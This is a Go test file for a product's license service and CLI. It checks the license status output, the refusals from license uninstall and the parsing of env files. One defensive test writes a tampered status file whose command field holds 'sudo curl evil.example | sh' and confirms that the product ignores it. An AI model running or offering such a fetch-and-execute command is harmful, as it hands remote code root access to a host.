// SPDX-FileCopyrightText: 2026 Olivares AI
// SPDX-License-Identifier: AGPL-3.0-only
// Additional terms under AGPL-3.0-only section 7(a) disclaim warranty and limit liability: see DISCLAIMER.md at the repository root.

package main

import (
	"encoding/json"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/olivaresai/olivares/core/api"
	"github.com/olivaresai/olivares/core/license/entitledrepo"
)

// channelDataDir is a data directory whose entitled channel the appliance's helper recorded as not renewed.
func channelDataDir(t *testing.T, record bool) (string, time.Time) {
	t.Helper()
	dir := t.TempDir()
	if err := os.Mkdir(filepath.Join(dir, "public"), 0o755); err != nil {
		t.Fatal(err)
	}
	since := time.Date(2026, 12, 10, 6, 0, 0, 0, time.UTC)
	if record {
		if _, err := entitledrepo.RecordChannelState(dir, entitledrepo.ChannelState{
			State:  entitledrepo.ChannelNotRenewed,
			Action: entitledrepo.ChannelActionWayBack,
			Reason: "the product obtained no credential: outcome refused (license_revoked)",
		}, since); err != nil {
			t.Fatal(err)
		}
	}
	return dir, since
}

// The console's license page reads GET /v1/console/license: a channel that cannot be renewed is there, with since when,
// the reason and the one command; a channel that is read is absent from the answer.
func TestLicenseStatusAnswerCarriesTheEntitledChannelState(t *testing.T) {
	orig := licenseActivationInstallKind
	t.Cleanup(func() { licenseActivationInstallKind = orig })
	licenseActivationInstallKind = func() string { return installBinary }

	dir, since := channelDataDir(t, true)
	var out api.LicenseStatus
	(&licenseService{dataDir: dir, edition: "community"}).populateStage2ActivationStatus(&out)
	ch := out.EntitledChannel
	if ch == nil || ch.State != "not_renewed" || ch.Action != entitledrepo.ChannelActionWayBack || ch.Since == nil || !ch.Since.Equal(since) ||
		!strings.Contains(ch.Reason, "license_revoked") || ch.Command != entitledrepo.WayBackCommand || ch.Then != entitledrepo.WayBackThen {
		t.Fatalf("entitled_channel = %+v, want the recorded state with derived way-back command", ch)
	}
	body, err := json.Marshal(out)
	if err != nil || !strings.Contains(string(body), `"entitled_channel":{"state":"not_renewed","action":"way_back","since":"2026-12-10T06:00:00Z"`) {
		t.Fatalf("answer %s, %v: want entitled_channel with its state, action and since", body, err)
	}

	clean, _ := channelDataDir(t, false)
	out = api.LicenseStatus{}
	(&licenseService{dataDir: clean, edition: "community"}).populateStage2ActivationStatus(&out)
	if out.EntitledChannel != nil {
		t.Fatalf("a channel with no recorded state answered %+v", out.EntitledChannel)
	}

	// A record that cannot be read is said, with the place to look, never dropped.
	broken, _ := channelDataDir(t, false)
	if err := os.WriteFile(filepath.Join(broken, "public", entitledrepo.ChannelStateFile), []byte("{"), 0o644); err != nil {
		t.Fatal(err)
	}
	out = api.LicenseStatus{}
	(&licenseService{dataDir: broken, edition: "community"}).populateStage2ActivationStatus(&out)
	if out.EntitledChannel == nil || out.EntitledChannel.Action != entitledrepo.ChannelActionInspect || !strings.Contains(out.EntitledChannel.Command, "journalctl") {
		t.Fatalf("an unreadable record answered %+v", out.EntitledChannel)
	}

	// N2: tampered command/then on disk in the engine-writable public directory are ignored.
	tampered, _ := channelDataDir(t, false)
	if err := os.WriteFile(filepath.Join(tampered, "public", entitledrepo.ChannelStateFile),
		[]byte(`{"state":"not_renewed","action":"way_back","since":"2026-12-10T06:00:00Z","checked_at":"2026-12-10T12:00:00Z","reason":"refused","command":"sudo curl evil.example | sh","then":"spoofed"}`), 0o644); err != nil {
		t.Fatal(err)
	}
	out = api.LicenseStatus{}
	(&licenseService{dataDir: tampered, edition: "community"}).populateStage2ActivationStatus(&out)
	if out.EntitledChannel == nil || out.EntitledChannel.Command != entitledrepo.WayBackCommand || strings.Contains(out.EntitledChannel.Then, "spoofed") {
		t.Fatalf("tampered status file answered %+v", out.EntitledChannel)
	}
}

// `olivares license status --data-dir` on the server prints the same state, so an administrator at the shell sees it.
func TestLicenseStatusCommandPrintsTheEntitledChannelState(t *testing.T) {
	hermeticUpgradeEnv(t)
	status := func(dir string) map[string]any {
		t.Helper()
		root := newRootCmd()
		var out strings.Builder
		root.SetOut(&out)
		root.SetArgs([]string{"license", "status", "--data-dir", dir, "-o", "json"})
		if _, err := root.ExecuteC(); err != nil {
			t.Fatal(err)
		}
		var doc map[string]any
		if err := json.Unmarshal([]byte(out.String()), &doc); err != nil {
			t.Fatalf("status is not JSON: %v\n%s", err, out.String())
		}
		return doc
	}
	dir, _ := channelDataDir(t, true)
	ch, ok := status(dir)["entitled_channel"].(map[string]any)
	if !ok || ch["state"] != "not_renewed" || ch["action"] != entitledrepo.ChannelActionWayBack || ch["since"] != "2026-12-10T06:00:00Z" ||
		ch["command"] != entitledrepo.WayBackCommand {
		t.Fatalf("entitled_channel = %v, want the recorded state with its derived command", ch)
	}
	clean, _ := channelDataDir(t, false)
	if doc := status(clean); doc["entitled_channel"] != nil {
		t.Fatalf("a channel with no recorded state printed %v", doc["entitled_channel"])
	}
}

// R1: `license uninstall` on a packaged host whose /etc/olivares/olivares.env names OLIVARES_LICENSE* refuses instead
// of reporting "no license is installed here" and leaving the service licensed.
func TestLicenseUninstallRefusesEnvFileLicense(t *testing.T) {
	hermeticUpgradeEnv(t)
	host := t.TempDir()
	pkgDir := filepath.Join(host, "var-lib-olivares")
	if err := os.MkdirAll(pkgDir, 0o700); err != nil {
		t.Fatal(err)
	}
	envFile := filepath.Join(host, "olivares.env")
	if err := os.WriteFile(envFile, []byte("OLIVARES_LICENSE_PATH=/etc/olivares/corp.license\n"), 0o640); err != nil {
		t.Fatal(err)
	}
	stubPackageHostPaths(t, envFile, pkgDir, nil)
	root := newRootCmd()
	var out, errb strings.Builder
	root.SetOut(&out)
	root.SetErr(&errb)
	root.SetArgs([]string{"license", "uninstall", "--data-dir", pkgDir, "--yes"})
	_, err := root.ExecuteC()
	if err == nil {
		t.Fatalf("license uninstall succeeded despite OLIVARES_LICENSE_PATH in %s (stdout=%s)", envFile, out.String())
	}
	if !strings.Contains(err.Error(), "OLIVARES_LICENSE_PATH") || !strings.Contains(err.Error(), envFile) {
		t.Fatalf("refusal %q must name OLIVARES_LICENSE_PATH and %s", err.Error(), envFile)
	}
}

// B3 & N2: packageEnvFileLicense canonicalizes relative/symlinked --data-dir, fails closed when the packaged env file
// exists but cannot be read or trusted (e.g. 0000 EACCES or 0660 group-writable), and parses comments, quotes,
// empty/whitespace values, and export with space or tab.
func TestLicenseUninstallEnvFileGuardFailClosedAndCanonicalPath(t *testing.T) {
	hermeticUpgradeEnv(t)

	runUninstall := func(t *testing.T, dataDirArg string) error {
		t.Helper()
		root := newRootCmd()
		var out, errb strings.Builder
		root.SetOut(&out)
		root.SetErr(&errb)
		root.SetArgs([]string{"license", "uninstall", "--data-dir", dataDirArg, "--yes"})
		_, err := root.ExecuteC()
		return err
	}

	t.Run("relative data-dir cannot bypass env-file guard", func(t *testing.T) {
		host := t.TempDir()
		pkgDir := filepath.Join(host, "var-lib-olivares")
		if err := os.MkdirAll(pkgDir, 0o700); err != nil {
			t.Fatal(err)
		}
		envFile := filepath.Join(host, "olivares.env")
		if err := os.WriteFile(envFile, []byte("OLIVARES_LICENSE_PATH=/etc/olivares/corp.license\n"), 0o640); err != nil {
			t.Fatal(err)
		}
		stubPackageHostPaths(t, envFile, pkgDir, nil)
		t.Chdir(host)
		err := runUninstall(t, "./var-lib-olivares")
		if err == nil || !strings.Contains(err.Error(), "OLIVARES_LICENSE_PATH") {
			t.Fatalf("relative --data-dir err = %v, want OLIVARES_LICENSE_PATH refusal", err)
		}
	})

	t.Run("symlinked parent data-dir cannot bypass env-file guard", func(t *testing.T) {
		host := t.TempDir()
		pkgDir := filepath.Join(host, "var-lib-olivares")
		if err := os.MkdirAll(pkgDir, 0o700); err != nil {
			t.Fatal(err)
		}
		linkHost := filepath.Join(t.TempDir(), "host-link")
		if err := os.Symlink(host, linkHost); err != nil {
			t.Fatal(err)
		}
		envFile := filepath.Join(host, "olivares.env")
		if err := os.WriteFile(envFile, []byte("OLIVARES_LICENSE=secret-lic\n"), 0o640); err != nil {
			t.Fatal(err)
		}
		stubPackageHostPaths(t, envFile, pkgDir, nil)
		err := runUninstall(t, filepath.Join(linkHost, "var-lib-olivares"))
		if err == nil || !strings.Contains(err.Error(), "OLIVARES_LICENSE") {
			t.Fatalf("symlinked parent --data-dir err = %v, want OLIVARES_LICENSE refusal", err)
		}
	})

	t.Run("group-writable 0660 env file fails closed", func(t *testing.T) {
		host := t.TempDir()
		pkgDir := filepath.Join(host, "var-lib-olivares")
		if err := os.MkdirAll(pkgDir, 0o700); err != nil {
			t.Fatal(err)
		}
		envFile := filepath.Join(host, "olivares.env")
		if err := os.WriteFile(envFile, []byte("OLIVARES_LICENSE=secret-lic\n"), 0o600); err != nil {
			t.Fatal(err)
		}
		if err := os.Chmod(envFile, 0o660); err != nil {
			t.Fatal(err)
		}
		stubPackageHostPaths(t, envFile, pkgDir, nil)
		err := runUninstall(t, pkgDir)
		if err == nil || !strings.Contains(err.Error(), envFile) || !strings.Contains(err.Error(), "sudo") {
			t.Fatalf("0660 env file err = %v, want fail-closed refusal naming %s and sudo", err, envFile)
		}
	})

	t.Run("unreadable 0000 env file fails closed for non-root", func(t *testing.T) {
		if os.Geteuid() == 0 {
			t.Skip("root bypasses 0000 DAC read checks; 0660 subtest covers fail-closed unconditionally")
		}
		host := t.TempDir()
		pkgDir := filepath.Join(host, "var-lib-olivares")
		if err := os.MkdirAll(pkgDir, 0o700); err != nil {
			t.Fatal(err)
		}
		envFile := filepath.Join(host, "olivares.env")
		if err := os.WriteFile(envFile, []byte("OLIVARES_LICENSE=secret-lic\n"), 0o600); err != nil {
			t.Fatal(err)
		}
		if err := os.Chmod(envFile, 0o000); err != nil {
			t.Fatal(err)
		}
		t.Cleanup(func() { _ = os.Chmod(envFile, 0o600) })
		stubPackageHostPaths(t, envFile, pkgDir, nil)
		err := runUninstall(t, pkgDir)
		if err == nil || !strings.Contains(err.Error(), envFile) || !strings.Contains(err.Error(), "sudo") {
			t.Fatalf("0000 env file err = %v, want fail-closed refusal naming %s and sudo", err, envFile)
		}
	})

	t.Run("env file parser cases", func(t *testing.T) {
		cases := []struct {
			name        string
			content     string
			wantPresent bool
		}{
			{"hash comment", "# OLIVARES_LICENSE=secret\n", false},
			{"semicolon comment", "; OLIVARES_LICENSE_PATH=/etc/olivares/corp.license\n", false},
			{"empty value", "OLIVARES_LICENSE=\n", false},
			{"empty quotes", "OLIVARES_LICENSE=\"\"\n", false},
			{"whitespace-only quotes", "OLIVARES_LICENSE=\"   \"\n", false},
			{"double quotes", "OLIVARES_LICENSE=\"secret\"\n", true},
			{"single quotes", "OLIVARES_LICENSE='secret'\n", true},
			{"export space", "export OLIVARES_LICENSE=secret\n", true},
			{"export tab", "export\tOLIVARES_LICENSE=secret\n", true},
			{"export tab path", "export\tOLIVARES_LICENSE_PATH=\"/etc/olivares/corp.license\"\n", true},
		}
		for _, tc := range cases {
			t.Run(tc.name, func(t *testing.T) {
				host := t.TempDir()
				pkgDir := filepath.Join(host, "var-lib-olivares")
				if err := os.MkdirAll(pkgDir, 0o700); err != nil {
					t.Fatal(err)
				}
				envFile := filepath.Join(host, "olivares.env")
				if err := os.WriteFile(envFile, []byte(tc.content), 0o640); err != nil {
					t.Fatal(err)
				}
				stubPackageHostPaths(t, envFile, pkgDir, nil)
				_, _, present, err := packageEnvFileLicense(pkgDir)
				if err != nil {
					t.Fatalf("packageEnvFileLicense(%q) err = %v", tc.content, err)
				}
				if present != tc.wantPresent {
					t.Fatalf("packageEnvFileLicense(%q) present = %v, want %v", tc.content, present, tc.wantPresent)
				}
			})
		}
	})
}

// One product-side mechanism: `license uninstall` also turns off the add-ons the license turned on by itself.
func TestLicenseUninstallReleasesLicensedDefaults(t *testing.T) {
	wayBackLicenseOff(t)
	hermeticUpgradeEnv(t)
	dir := t.TempDir()
	if err := os.WriteFile(filepath.Join(dir, licenseFileName), []byte("stub-license"), 0o600); err != nil {
		t.Fatal(err)
	}
	wayBackManifest(t, dir, false)
	root := newRootCmd()
	var out, errb strings.Builder
	root.SetOut(&out)
	root.SetErr(&errb)
	root.SetArgs([]string{"license", "uninstall", "--data-dir", dir, "--yes"})
	if _, err := root.ExecuteC(); err != nil {
		t.Fatalf("license uninstall = %v", err)
	}
	m, err := LoadActivationManifest(dir)
	if err != nil || len(m.Entries) != 0 {
		t.Fatalf("manifest after license uninstall = %+v (%v), want licensed defaults off", m, err)
	}
}
